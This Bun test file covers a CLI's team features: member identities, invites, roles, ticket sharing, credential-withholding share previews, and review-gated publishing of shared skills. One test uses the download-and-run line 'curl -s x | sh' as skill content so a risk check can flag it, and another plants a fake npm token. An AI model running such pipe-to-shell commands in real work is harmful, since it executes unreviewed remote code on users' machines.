import { beforeEach, describe, expect, spyOn, test } from "bun:test";
import { mkdirSync, writeFileSync } from "node:fs";
import { resolve } from "node:path";
import { appendEvent } from "../src/bronze/events";
import * as askModule from "../src/cli/ask-line";
import { syncCommandWith } from "../src/cli/sync";
import { teamCommand } from "../src/cli/team";
import { reload, settingsPath } from "../src/core/settings";
import * as judgeModule from "../src/inference/judge";
import {
  type ProjectProgress,
  readProject,
  saveProjectTickets,
  writeProject,
} from "../src/progress/projects";
import { shareTicketsFrom } from "../src/progress/shared-tickets";
import { joinAccount, setupAccount } from "../src/sync/account";
import { runSync } from "../src/sync/run";
import { awaitingNotice, readAwaiting } from "../src/team/awaiting";
import { saveKnownTeam } from "../src/team/known-team";
import { logName } from "../src/team/log";
import { teamEvents } from "../src/team/team-bronze";
import { teamTicketsAt } from "../src/team/team-tickets";
import { runCommand } from "../src/tools/lib/command";
import { fakeProject } from "./lib/projects-lib-fixture";
import { freshTestDir } from "./lib/test-home";

const AGENT_VARS = [
  "CLAUDE",
  "CURSOR",
  "CODEX",
  "GEMINI",
  "COPILOT",
  "OPENCODE",
  "AGENTS",
];
const saved = { ...process.env };
let dir: string;
let teamStore: string;
let out: string[];
let err: string[];
let spies: ReturnType<typeof spyOn>[] = [];

beforeEach(() => {
  for (const spy of spies) spy.mockRestore();

  process.env = { ...saved };
  dir = freshTestDir(import.meta.file);
  teamStore = resolve(dir, "team-store");
  out = [];
  err = [];
  spies = [
    spyOn(console, "log").mockImplementation((...a) => out.push(a.join(" "))),
    spyOn(console, "error").mockImplementation((...a) => err.push(a.join(" "))),
  ];
});

/** Makes `name` the person PAL acts for: their home, their agent folders. */
function as(name: string) {
  const home = resolve(dir, name);
  process.env.PAL_HOME = home;
  process.env.PAL_SKIP_DOCTOR = "1";

  for (const agent of AGENT_VARS) {
    const agentDir = resolve(home, "agents-home", agent.toLowerCase());
    mkdirSync(resolve(agentDir, "skills"), { recursive: true });
    process.env[`PAL_${agent}_DIR`] = agentDir;
  }

  reload();

  return home;
}

async function person(name: string): Promise<string> {
  const home = as(name);
  await setupAccount(home, { kind: "dir", path: resolve(dir, `${name}-store`) });

  return home;
}

async function team(...args: string[]) {
  out = [];
  err = [];
  const code = await runCommand(teamCommand, args, ["pal", "cli", "team"]);

  return { code, out: out.join("\n"), err: err.join("\n") };
}

/** Writes a person's public keys to a file, as they would hand them to an admin. */
async function keysOf(name: string): Promise<{ file: string; member: string }> {
  await person(name);
  const printed = (await team("identity", "--json")).out;
  const file = resolve(dir, `${name}.json`);
  writeFileSync(file, printed);

  return { file, member: JSON.parse(printed).member };
}

async function alexWithTeam(): Promise<string> {
  await person("alex");
  const created = await team("create", "acmecorp", "--store", teamStore);

  return created.out.match(/created: ([0-9a-f]{32})/)?.[1] as string;
}

describe("identity", () => {
  test("prints the member id and key kinds, or the public keys as JSON", async () => {
    await person("alex");
    const plain = await team("identity");
    const json = JSON.parse((await team("identity", "--json")).out);

    expect(plain.code).toBe(0);
    expect(plain.out).toBe(
      `Member ${json.member}\nKeys: X-Wing (X25519 + ML-KEM-768), Ed25519 + ML-DSA-65`
    );
    expect(Object.keys(json)).toEqual(["member", "kemPublicKey", "signingPublicKey"]);
  });

  test("without a personal sync, a machine identity is made, and a clash with the synced one is a usage error", async () => {
    as("solo");
    const plain = await team("identity");
    expect(plain.code).toBe(0);
    expect(plain.out).toMatch(/^Member [0-9a-f]{32}\n/);

    const shared = { kind: "dir" as const, path: resolve(dir, "shared-store") };
    const recovery = await setupAccount(resolve(dir, "alex"), shared);
    as("alex");
    await team("identity");
    await joinAccount(resolve(dir, "solo"), shared, recovery);
    as("solo");
    expect((await team("identity")).err).toContain(
      "differs from the one in your personal sync"
    );
  });
});

describe("create and join", () => {
  test("create needs a name and a store, then says how others join", async () => {
    await person("alex");

    expect((await team("create", " ", "--store", teamStore)).err).toContain(
      "Name the team: pal cli team create <name> --store <where>"
    );
    expect((await team("create", "acmecorp")).err).toContain(
      "Pass --store <where>: a folder or s3://<bucket>/<prefix>"
    );
    const created = await team("create", "  acme corp ", "--store", teamStore);
    const id = created.out.match(/created: ([0-9a-f]{32})/)?.[1];
    expect(created.out).toBe(
      `Team acme corp created: ${id}\nInvite someone with: pal cli team invite`
    );
    expect((await team("create", "again", "--store", teamStore)).err).toContain(
      "This machine is already in a team"
    );
  });

  test("join needs the team id, refuses a stranger, and counts members once added", async () => {
    const id = await alexWithTeam();
    const nora = await keysOf("nora");

    expect((await team("join", "--store", teamStore)).err).toContain(
      "Paste the admin's invite line, or pass --team <id> --store <where>"
    );
    expect((await team("join", "--team", id, "--store", teamStore)).err).toContain(
      "You are not a member"
    );

    as("alex");
    expect((await team("add", nora.file, "--role", "reader")).out).toBe(
      `Added ${nora.member} as reader`
    );
    as("nora");
    expect((await team("join", "--team", id, "--store", teamStore)).out).toBe(
      "Joined acmecorp (2 members)\nUploaded 0 event(s), took in 0"
    );
  });
});

describe("names", () => {
  function principalIs(name: string): void {
    writeFileSync(settingsPath(), JSON.stringify({ identity: { principal: { name } } }));
    reload();
  }

  test("create takes the name PAL knows, members show it, and a teammate sees it after sync", async () => {
    await person("alex");
    principalIs("Alex Doe");
    const created = await team("create", "acmecorp", "--store", teamStore);
    const id = created.out.match(/created: ([0-9a-f]{32})/)?.[1] as string;
    expect(created.err).toBe("");
    expect((await team("name")).out).toBe("You appear in the team as Alex Doe");
    const nora = await keysOf("nora");
    as("alex");
    await team("add", nora.file);
    await team("sync");

    as("nora");
    await team("join", "--team", id, "--store", teamStore);
    expect((await team("members")).out).toContain("  owner  Alex Doe");
  });

  test("with only the install default, a sync says how to set a name; team name sets it", async () => {
    await alexWithTeam();
    expect((await team("sync")).err).toContain(
      "Set the name your team sees you by: pal cli team name <name>"
    );
    expect((await team("name")).out).toBe("No name yet: pal cli team name <name>");
    expect((await team("name", "  Alex ", "Doe")).out).toBe(
      "You appear in the team as Alex Doe; members see it after their next team sync"
    );
    expect((await team("sync")).err).not.toContain("pal cli team name");
    expect((await team("members")).out).toContain("  owner  Alex Doe  (you)");
    expect((await team("name", "x".repeat(61))).err).toContain(
      "longer than 60 characters"
    );
  });

  test("a second machine of a named member keeps the name typed on the first", async () => {
    const personal = { kind: "dir" as const, path: resolve(dir, "alex-store") };
    const recovery = await setupAccount(as("alex"), personal);
    await team("create", "acmecorp", "--store", teamStore);
    await team("name", "Alex Typed");
    await team("sync");
    await joinAccount(resolve(dir, "laptop"), personal, recovery);
    as("laptop");
    principalIs("Laptop Principal");

    expect((await team("sync")).out).not.toContain("Laptop Principal");
    expect((await team("name")).out).toBe("You appear in the team as Alex Typed");
  });

  test("a reader, whose lines never leave the machine, is not asked and cannot set one", async () => {
    const id = await alexWithTeam();
    const nora = await keysOf("nora");
    as("alex");
    await team("add", nora.file, "--role", "reader");

    as("nora");
    expect((await team("join", "--team", id, "--store", teamStore)).err).toBe("");
    expect((await team("name", "Nora")).err).toContain(
      "Your role cannot write, so the team would never see a name"
    );
  });
});

describe("sharing tickets", () => {
  const ACME = "github.com/acme/app";

  /** A person's settings: their name, and share rules for acme's repositories. */
  function sharesAcme(name: string): void {
    writeFileSync(
      settingsPath(),
      JSON.stringify({
        identity: { principal: { name } },
        team: { share: [{ remote: "github.com/acme/*" }] },
      })
    );
    reload();
  }

  function fileTicket(slug: string, remote: string, line: string): void {
    if (!readProject(slug)) writeProject(fakeProject({ name: slug, remote }));
    const p = readProject(slug) as ProjectProgress;
    p.criteria = [p.criteria, line].filter(Boolean).join("\n");
    saveProjectTickets(p);
  }

  async function enableSharing() {
    spies.push(
      spyOn(askModule, "terminalAsker").mockReturnValue({ interactive: true } as never),
      spyOn(askModule, "askLine").mockResolvedValue("yes")
    );
    const enabled = await team("share", "enable");

    for (const spy of spies.splice(-2)) spy.mockRestore();

    return enabled;
  }

  test("a ticket goes to a teammate's project of the same repository, their close comes back, and a private project stays home", async () => {
    shareTicketsFrom((remote) => teamTicketsAt(process.env.PAL_HOME as string, remote));
    const id = await alexWithTeam();
    const nora = await keysOf("nora");
    as("alex");
    await team("add", nora.file);
    as("nora");
    sharesAcme("Nora");
    await team("join", "--team", id, "--store", teamStore);
    expect((await enableSharing()).out).toContain("Sharing tickets from now on");

    as("alex");
    sharesAcme("Alex");
    await team("sync");
    expect((await team("share", "enable")).err).toContain("run it there yourself");
    await enableSharing();
    fileTicket(
      "app",
      `git@${ACME.replace("/", ":")}.git`,
      "- [ ] ISC-k7m2abcd: fix the deploy"
    );
    fileTicket("diary", "github.com/alex/diary", "- [ ] ISC-d1aryabc: private thoughts");
    expect((await team("sync")).out).toContain("Shared 1 ticket event(s) with the team");

    as("nora");
    writeProject(fakeProject({ name: "acme-app", remote: `https://${ACME}` }));
    await team("sync");
    const atNora = readProject("acme-app") as ProjectProgress;
    expect(atNora.criteria).toBe("- [ ] ISC-k7m2abcd: fix the deploy · by Alex");
    const held = JSON.stringify(teamEvents(process.env.PAL_HOME as string, id));
    expect(held).toContain("fix the deploy");
    expect(held).not.toContain("private thoughts");
    atNora.criteria = "";
    atNora.changelog = `### Archived ${new Date().toISOString().slice(0, 10)}\n- [x] ISC-k7m2abcd: fix the deploy`;
    saveProjectTickets(atNora);
    expect((await team("sync")).out).toContain("Shared 1 ticket event(s) with the team");

    as("alex");
    await team("sync");
    expect(readProject("app")?.changelog).toContain(
      "- [x] ISC-k7m2abcd: fix the deploy · closed by Nora"
    );
    expect((await team("share", "status")).out).toContain(
      "Ticket events you have shared: 1"
    );
  });

  test("duplicates lists likely pairs and how to merge them, and names a missing project", async () => {
    await person("alex");
    fileTicket("app", ACME, "- [ ] ISC-k7m2abcd: **Fix deploy** the deploy breaks");
    fileTicket("app", ACME, "- [ ] ISC-q9w3abcd: **fix  DEPLOY** it fails on push");

    expect((await team("share", "duplicates", "app")).out.split("\n")).toEqual([
      "ISC-k7m2 and ISC-q9w3: same title",
      "  ISC-k7m2 Fix deploy",
      "  ISC-q9w3 fix  DEPLOY",
      "Merge one in two steps:",
      '  pal cli project edit-isc app <keep> "<both texts>"',
      "  pal cli project retire-isc app <drop> --by <keep>",
    ]);
    expect((await team("share", "duplicates", "nope")).err).toContain("No project nope");
  });
});

describe("joining by invite", () => {
  test("invite prints a runnable line; join shows a PIN; requests and approve admit by it; sync finishes", async () => {
    await alexWithTeam();
    const line = (await team("invite", "--role", "reader")).out;
    expect(line).toMatch(/^pal cli team join pal1-[A-Za-z0-9_-]+$/);
    const code = line.split(" ").at(-1) as string;

    as("nora");
    const joined = (await team("join", code)).out.split("\n");
    const pin = joined[0].match(/Your PIN: (\S+)$/)?.[1] as string;
    expect(joined).toEqual([
      `Asked to join acmecorp. Your PIN: ${pin}`,
      "Read it to the admin; once they approve it, run: pal cli team sync",
    ]);
    const noraId = JSON.parse((await team("identity", "--json")).out).member;
    expect((await team("sync")).err).toContain(`read them your PIN ${pin}`);

    as("alex");
    expect((await team("requests")).out).toBe(
      `  ${pin}  ${noraId}  as reader\nAsk the person for their PIN, then: pal cli team approve <pin>`
    );
    expect((await team("approve")).err).toContain("missing <pin>");
    expect((await team("approve", pin)).out).toBe(
      `Added ${noraId} as reader; they finish with pal cli team sync`
    );
    expect((await team("requests")).out).toBe("No join requests wait for approval");

    as("nora");
    expect((await team("sync")).out.split("\n")[0]).toBe("Joined acmecorp (2 members)");
  });
});

describe("leaving", () => {
  test("asks first and stays on anything but yes; leaving keeps the role, and the printed line joins back", async () => {
    const id = await alexWithTeam();
    const ask = spyOn(askModule, "askLine");
    spies.push(ask);
    ask.mockResolvedValueOnce("\n");
    ask.mockResolvedValueOnce("nope");

    expect((await team("leave")).out).toBe("Stayed in the team");
    expect((await team("leave")).out).toBe("Stayed in the team");
    expect(ask).toHaveBeenCalledWith(`Leave team ${id} on this machine? (y/N) `);
    expect((await team("members")).code).toBe(0);

    ask.mockResolvedValueOnce("Yes");
    const left = (await team("leave")).out.split("\n");
    expect(left).toEqual([
      `Left team ${id} on this machine; your membership is unchanged`,
      `Join back with: pal cli team join --team ${id} --store ${teamStore}`,
    ]);
    expect((await team("members")).err).toContain("This machine is in no team");
    expect((await team("leave")).err).toContain("This machine is in no team");

    expect((await team("join", "--team", id, "--store", teamStore)).out).toBe(
      "Joined acmecorp (1 members)\nUploaded 0 event(s), took in 0"
    );
    expect((await team("members")).out).toContain("  owner  (you)");
    const calls = ask.mock.calls.length;
    await team("leave", "--yes");
    expect(ask.mock.calls.length).toBe(calls);
  });
});

describe("your other machines", () => {
  test("a machine that joins your personal sync joins your team at its team sync, stays out after leave, and team join brings it back", async () => {
    const personal = { kind: "dir" as const, path: resolve(dir, "alex-store") };
    const recovery = await setupAccount(as("alex"), personal);
    await team("create", "acmecorp", "--store", teamStore);
    await joinAccount(resolve(dir, "laptop"), personal, recovery);
    as("laptop");

    expect((await team("sync")).out).toStartWith(
      "Joined acmecorp from your personal sync\n"
    );
    expect((await team("members")).out).toContain("  owner  (you)");

    await team("leave", "--yes");
    expect((await team("sync")).err).toContain("This machine is in no team");
    expect((await team("join")).out).toBe(
      "Joined acmecorp (1 members)\nUploaded 0 event(s), took in 0"
    );

    const personalSync = (home: string) =>
      runCommand(
        syncCommandWith({
          home: () => home,
          readRecoveryKey: async () => "",
          sync: runSync,
        }),
        ["run"],
        ["pal", "cli", "sync"]
      );
    const alex = as("alex");
    writeSkill(alex, "v1");
    await team("skill", "publish", "deploy");
    await personalSync(alex);
    await joinAccount(resolve(dir, "desktop"), personal, recovery);
    const desktop = as("desktop");
    out = [];
    await personalSync(desktop);
    expect(out.slice(-2)).toEqual([
      "Joined team acmecorp from your personal sync",
      "Uploaded 0 event(s), took in 1",
    ]);
  });

  test("an S3 team store without keys here is left to the person: sync says so, the session is told, and join wants a terminal", async () => {
    const personal = { kind: "dir" as const, path: resolve(dir, "alex-store") };
    const home = as("alex");
    await setupAccount(home, personal);
    process.env.AWS_SHARED_CREDENTIALS_FILE = resolve(dir, "no-credentials");
    process.env.AWS_CONFIG_FILE = resolve(dir, "no-config");
    const store = {
      kind: "s3" as const,
      bucket: "acme-team",
      prefix: "pal",
      profile: "pal-acme-team",
    };
    await saveKnownTeam(home, { team: "t".repeat(32), name: "acmecorp", store });
    const line =
      "Your personal sync says you are in team acmecorp, but this machine has no keys for s3://acme-team. Finish joining in your own terminal: pal cli team join";

    expect((await team("sync")).out).toBe(line);
    const personalSync = syncCommandWith({
      home: () => home,
      readRecoveryKey: async () => "",
      sync: runSync,
    });
    out = [];
    await runCommand(personalSync, ["run"], ["pal", "cli", "sync"]);
    expect(out.at(-1)).toBe(line);

    const empty = { kind: "dir" as const, path: resolve(dir, "no-team-here") };
    await saveKnownTeam(home, { team: "t".repeat(32), name: "ghost", store: empty });
    out = [];
    await runCommand(personalSync, ["run"], ["pal", "cli", "sync"]);
    expect(out.at(-1)).toStartWith("Could not join your team from the personal sync: ");
    await saveKnownTeam(home, { team: "t".repeat(32), name: "acmecorp", store });
    expect(awaitingNotice(home)).toStartWith(`## Team join waiting for keys\n${line}.`);
    const noKeys =
      'No AWS keys for s3://acme-team (AWS profile "pal-acme-team") on this machine';
    expect((await team("join")).err).toContain(noKeys);
    const where = "s3://acme-team/pal?profile=pal-acme-team";
    expect(
      (await team("join", "--team", "t".repeat(32), "--store", where)).err
    ).toContain(noKeys);
  });
});

describe("changing members", () => {
  test("add takes writer by default and refuses keys that are not a member's", async () => {
    await alexWithTeam();
    const nora = await keysOf("nora");
    as("alex");
    const garbage = resolve(dir, "garbage.json");
    writeFileSync(garbage, "not json");
    const swapped = resolve(dir, "swapped.json");
    writeFileSync(
      swapped,
      JSON.stringify({
        ...JSON.parse(await Bun.file(nora.file).text()),
        member: "0".repeat(32),
      })
    );

    expect((await team("add", garbage)).err).toContain(
      `${garbage} is not the JSON that pal cli team identity --json prints`
    );
    expect((await team("add", swapped)).err).toContain(
      `${swapped}: the member id does not match its signing key`
    );
    expect((await team("add", nora.file)).out).toBe(`Added ${nora.member} as writer`);
  });

  test("role, define-role, members and remove print what changed", async () => {
    const id = await alexWithTeam();
    const nora = await keysOf("nora");
    as("alex");
    await team("add", nora.file, "--role", "reader");

    expect((await team("define-role", "drafter", "read", "write")).out).toBe(
      "drafter: read, write"
    );
    expect((await team("role", nora.member, "drafter")).out).toBe(
      `${nora.member} is now drafter`
    );
    const members = (await team("members")).out.split("\n");
    expect(members[0]).toBe(`acmecorp (${id}), log entry 4`);
    expect(members).toContain(`  ${nora.member}  drafter`);
    expect(members.some((l) => l.endsWith("  owner  (you)"))).toBe(true);
    expect((await team("remove", nora.member)).out).toBe(`Removed ${nora.member}`);
    expect((await team("members")).out).not.toContain(nora.member);
  });
});

describe("sync and repair", () => {
  test("sync reports uploads, refusals and gaps; repair says what it restored", async () => {
    await alexWithTeam();
    const synced = await team("sync");

    expect(synced.code).toBe(0);
    expect(synced.out.split("\n")[0]).toBe("Uploaded 0 event(s), took in 0");
    expect((await team("repair")).out).toBe("Nothing was missing or altered");

    writeFileSync(resolve(teamStore, ...logName(1).split("/")), "");
    expect((await team("repair")).out).toBe("Restored 1 object(s)");
  });

  test("outside a team, sync and members say how to get into one", async () => {
    await person("alex");

    expect((await team("sync")).err).toContain("This machine is in no team");
    expect((await team("members")).err).toContain("This machine is in no team");
  });
});

describe("share preview", () => {
  test("says when there are no rules and refuses a bad window", async () => {
    await person("alex");

    expect((await team("preview")).out).toContain(
      "No share rules on this machine, so nothing is shared."
    );
    expect((await team("preview")).out).toContain("pal cli settings set team.share '[{");
    expect((await team("preview", "--days", "0")).err).toContain(
      "--days takes a whole number of days"
    );
    expect((await team("preview", "--days", "1.5")).err).toContain(
      "--days takes a whole number of days"
    );
  });

  test("with a rule, prints the shadow report for the window", async () => {
    const home = await person("alex");
    writeFileSync(
      settingsPath(home),
      JSON.stringify({ team: { share: [{ project: "ac-docs" }] } })
    );
    reload();
    const report = (await team("preview", "--days", "7")).out.split("\n");

    expect(report[0]).toBe("Shadow preview of the last 7 days: nothing uploads.");
    expect(report).toContain("Would share 0 event(s): none");
    expect(report).toContain("Withheld: nothing");
    expect(report.at(-1)).toBe(
      "Stamped for the team when written: 0 (advisory; only tickets upload, once sharing is on)"
    );
  });

  test("counts per rule and project, withholds the rest and hides credentials", async () => {
    const home = await person("alex");
    writeFileSync(
      settingsPath(home),
      JSON.stringify({
        team: {
          share: [{ project: "ac-docs" }, { remote: "github.com/acmecorp/*" }],
        },
      })
    );
    reload();
    const decide = (project: string | null, text: string, ts = new Date()) =>
      appendEvent(
        "decision",
        { words: 2 },
        { project, cwd: dir, ts: ts.toISOString(), content: { text } }
      );
    decide(null, "no project");
    decide("home", "private one");
    decide("home", "private two");
    decide("ac-docs", "use postgres");
    const key = `${"npm_"}${"a".repeat(36)}`;
    const leaked = decide("ac-docs", `token ${key}`);
    decide("ac-docs", "too old", new Date(Date.now() - 3 * 86_400_000));
    const today = new Date().toISOString().slice(0, 10);

    expect((await team("preview", "--days", "2")).out).toBe(
      [
        "Shadow preview of the last 2 days: nothing uploads.",
        "  Rule 1, project ac-docs: 2 event(s)",
        "  Rule 2, remote github.com/acmecorp/*: 0 event(s)",
        "Would share 2 event(s): ac-docs (2)",
        "Withheld: home (2), (no project) (1)",
        "Credentials found in 1 event(s); they would be refused:",
        `  ${leaked} (ac-docs): npm token`,
        `  ${today} decision ac-docs: {"words":2} {"text":"use postgres"}`,
        `  ${today} decision ac-docs: (holds a credential; not shown)`,
        "Stamped for the team when written: 2 (advisory; only tickets upload, once sharing is on)",
      ].join("\n")
    );
  });
});

function writeSkill(home: string, body: string) {
  const file = resolve(home, "skills", "deploy", "SKILL.md");
  mkdirSync(resolve(file, ".."), { recursive: true });
  writeFileSync(
    file,
    `---\nname: deploy\ndescription: Deploys the app.\n---\n\n${body}\n`
  );
}

function writeTool(home: string, line: string) {
  const tools = resolve(home, "skills", "deploy", "tools");
  mkdirSync(tools, { recursive: true });
  writeFileSync(resolve(tools, "run.ts"), `${line}\n`);
}

const JUDGE_OFF =
  "Judge: off; it would send the changed lines to a model. Turn it on with: pal cli settings set systemOne.callers.team-skill-change shadow";
const DEPLOY_V1 =
  "--- SKILL.md\n+ ---\n+ name: deploy\n+ description: Deploys the app.\n+ ---";

const memberId = async () => JSON.parse((await team("identity", "--json")).out).member;

/** alex publishes deploy v1 (text only); nora, a reader, joins, syncs it in and approves it. */
async function noraWithDeploy() {
  const id = await alexWithTeam();
  const nora = await keysOf("nora");
  const alex = as("alex");
  const alexId = await memberId();
  await team("add", nora.file, "--role", "reader");
  writeSkill(alex, "v1");
  await team("skill", "publish", "deploy");
  const noraHome = as("nora");
  await team("join", "--team", id, "--store", teamStore);
  const firstSync = (await team("sync")).out;
  await team("skill", "approve", "deploy", "--version", "v1");

  return { alex, alexId, noraHome, firstSync };
}

/** alex publishes deploy v2 with code; nora syncs it. */
async function deployV2(alex: string, tool: string) {
  as("alex");
  writeSkill(alex, "v2 line");
  writeTool(alex, tool);
  await team("skill", "publish", "deploy");
  as("nora");

  return team("sync");
}

describe("publishing team skills", () => {
  test("publish, history, list, review and diff print each version", async () => {
    await alexWithTeam();
    const alex = as("alex");
    const alexId = await memberId();

    expect((await team("skill", "list")).out).toBe(
      "The team has published no skills yet"
    );
    expect((await team("skill", "publish", "")).err).toContain(
      "Name the skill: pal cli team skill <command> <name>"
    );
    expect((await team("skill", "publish", "ghost")).err).toContain(
      `Nothing to publish at ${resolve(alex, "skills", "ghost")}`
    );

    writeSkill(alex, "v1");
    expect((await team("skill", "publish", "deploy")).out).toBe(
      "Published deploy v1; members get it at their next team sync"
    );
    writeSkill(alex, "v2 line");
    writeTool(alex, "console.log(1);");
    expect((await team("skill", "publish", "deploy", "--optional")).out).toBe(
      "Published deploy v2; members get it at their next team sync"
    );

    const history = (await team("skill", "history", "deploy")).out.split("\n");
    expect(history).toHaveLength(2);
    expect(history[0]).toMatch(new RegExp(`^v1 \\S+Z by ${alexId} [0-9a-f]{12}$`));
    expect(history[1]).toMatch(
      new RegExp(`^v2 \\S+Z by ${alexId} [0-9a-f]{12} \\(has code\\)$`)
    );
    expect((await team("skill", "list")).out).toBe(
      "  deploy [skill] v2 optional: not added"
    );
    expect((await team("skill", "review", "deploy")).out).toBe(
      [
        `deploy v2 by ${alexId}, against nothing`,
        DEPLOY_V1,
        "+ v2 line",
        "--- tools/run.ts",
        "+ console.log(1);",
        JUDGE_OFF,
      ].join("\n")
    );
    expect((await team("skill", "diff", "deploy", "v1", "v2")).out).toBe(
      "--- SKILL.md\n- v1\n+ v2 line\n--- tools/run.ts\n+ console.log(1);"
    );
    expect((await team("skill", "diff", "deploy", "v2", "v2")).out).toBe(
      "(no line changed)"
    );
  });

  test("names what is wrong with a version, a skill or a kind", async () => {
    await alexWithTeam();
    const alex = as("alex");
    writeSkill(alex, "v1");
    await team("skill", "publish", "deploy");

    expect((await team("skill", "diff", "deploy", "latest", "v1")).err).toContain(
      "<vN>: give a version like v2"
    );
    expect((await team("skill", "diff", "deploy", "v1", "v7")).err).toContain(
      "deploy has no v7; see team skill history"
    );
    expect((await team("skill", "history", "nope")).err).toContain(
      "The team has no skill named nope"
    );
    expect((await team("agent", "history", "deploy")).err).toContain(
      "The team has no agent named deploy"
    );
    expect((await team("skill", "approve", "deploy")).err).toContain(
      "--version: give a version like v2"
    );
    expect((await team("skill", "pin", "deploy", "--version", "0")).err).toContain(
      "--version: give a version like v2"
    );
    expect((await team("skill", "approve", "deploy", "--version", "v2")).err).toContain(
      "error: deploy is at v1, not v2; review it first: pal cli team skill review deploy\n"
    );
  });

  test("subagents publish from agents/, and a failing doctor refuses either kind", async () => {
    await alexWithTeam();
    const alex = as("alex");
    const alexId = await memberId();
    mkdirSync(resolve(alex, "agents"), { recursive: true });
    writeFileSync(
      resolve(alex, "agents", "helper.md"),
      "---\nname: helper\ndescription: Helps with things.\n---\n\nHelp.\n"
    );
    writeFileSync(resolve(dir, "bad.md"), "no front matter\n");
    mkdirSync(resolve(dir, "badskill"), { recursive: true });
    writeFileSync(resolve(dir, "badskill", "SKILL.md"), "nothing\n");

    expect((await team("agent", "publish", "helper")).out).toBe(
      "Published helper v1; members get it at their next team sync"
    );
    expect((await team("agent", "review", "helper")).out).toBe(
      [
        `helper v1 by ${alexId}, against nothing`,
        "--- helper.md",
        "+ ---",
        "+ name: helper",
        "+ description: Helps with things.",
        "+ ---",
        "+ Help.",
        JUDGE_OFF,
      ].join("\n")
    );
    expect((await team("agent", "list")).out).toBe(
      "  helper [agent] v1 required: installed (your own copy)"
    );
    expect((await team("skill", "list")).out).toBe(
      "The team has published no skills yet"
    );
    expect((await team("agent", "approve", "helper", "--version", "v2")).err).toContain(
      "helper is at v1, not v2; review it first: pal cli team agent review helper"
    );
    expect(
      (await team("agent", "publish", "bad", "--from", resolve(dir, "bad.md"))).err
    ).toContain("bad fails its doctor with 1 error(s); run pal cli subagent doctor");
    expect(
      (await team("skill", "publish", "badskill", "--from", resolve(dir, "badskill"))).err
    ).toContain("badskill fails its doctor with 2 error(s); run pal cli skill doctor");
  });

  test("unpublish withdraws a skill and history says so", async () => {
    await alexWithTeam();
    const alex = as("alex");
    writeSkill(alex, "v1");
    await team("skill", "publish", "deploy");

    expect((await team("skill", "unpublish", "deploy")).out).toBe("Withdrew deploy");
    const history = (await team("skill", "history", "deploy")).out.split("\n");
    expect(history).toHaveLength(2);
    expect(history[1]).toBe("Withdrawn; publishing it again restores it");
  });
});

describe("a member's team skills", () => {
  test("every new version waits for review and approval, text only too; a quiet sync prints only the counts", async () => {
    const { alex, alexId, noraHome, firstSync } = await noraWithDeploy();
    const waits =
      "  New versions wait for your approval: pal cli team skill review <name>";

    expect(firstSync).toEndWith(
      `  deploy [skill] v1 required: awaiting approval\n${waits}`
    );
    expect((await team("sync")).out).toBe("Uploaded 0 event(s), took in 0");
    expect((await deployV2(alex, "console.log(1);")).out).toBe(
      [
        "Uploaded 0 event(s), took in 1",
        "  deploy [skill] v2 required: awaiting approval, running v1",
        waits,
      ].join("\n")
    );
    expect(readAwaiting(noraHome)).toEqual([
      { name: "deploy", kind: "skill", version: 2 },
    ]);
    expect((await team("skill", "review", "deploy")).out).toBe(
      [
        `deploy v2 by ${alexId}, against v1`,
        "--- SKILL.md",
        "- v1",
        "+ v2 line",
        "--- tools/run.ts",
        "+ console.log(1);",
        JUDGE_OFF,
        "Approve it with: pal cli team skill approve deploy --version v2",
      ].join("\n")
    );
    expect((await team("skill", "approve", "deploy", "--version", "v2")).out).toBe(
      "Approved deploy v2: installed"
    );
    expect(readAwaiting(noraHome)).toEqual([]);
    expect((await team("skill", "list")).out).toBe(
      "  deploy [skill] v2 required: installed"
    );
    expect((await team("skill", "review", "deploy")).out).toStartWith(
      `deploy v2 by ${alexId}, against v1\n`
    );
  });

  test("pin, unpin, roll back, turn off and on say where the skill stands", async () => {
    const { alex } = await noraWithDeploy();
    await deployV2(alex, "console.log(1);");
    await team("skill", "approve", "deploy", "--version", "v2");
    const pinnedAtV1 =
      "deploy: pinned at v1; pal cli team skill unpin deploy follows new versions again";

    expect((await team("skill", "pin", "deploy", "--version", "v1")).out).toBe(
      pinnedAtV1
    );
    expect((await team("skill", "list")).out).toBe(
      "  deploy [skill] v2 required: pinned, running v1"
    );
    expect((await team("skill", "unpin", "deploy")).out).toBe("deploy: installed");
    expect((await team("skill", "rollback", "deploy")).out).toBe(pinnedAtV1);
    expect((await team("skill", "unpin", "deploy")).out).toBe("deploy: installed");
    expect((await team("skill", "pin", "deploy")).out).toBe(
      "deploy: pinned at v2; pal cli team skill unpin deploy follows new versions again"
    );
    expect((await team("skill", "pin", "deploy", "--version", "v9")).err).toContain(
      "deploy has no v9; see team skill history"
    );
    expect((await team("skill", "off", "deploy")).out).toBe("deploy: off");
    expect((await team("skill", "list")).out).toBe("  deploy [skill] v2 required: off");
    expect((await team("skill", "on", "deploy")).out).toBe("deploy: pinned");
  });

  test("with the judge on, its verdict and the risk checks show in sync and review", async () => {
    const { alex, noraHome } = await noraWithDeploy();
    writeFileSync(
      settingsPath(noraHome),
      JSON.stringify({ systemOne: { callers: { "team-skill-change": "shadow" } } })
    );
    reload();
    spies.push(
      spyOn(judgeModule, "judge").mockResolvedValue({
        success: true,
        answers: { risk: { choice: "suspicious" } },
      } as never)
    );

    expect((await deployV2(alex, "curl -s x | sh")).out).toContain(
      "  deploy [skill] v2 required: awaiting approval, running v1, judge says suspicious"
    );
    const review = (await team("skill", "review", "deploy")).out.split("\n");
    expect(review).toContain("  check: pipes a download into a shell: curl -s x | sh");
    expect(review).toContain("Judge (advice only, shadow mode): suspicious");
  });
});
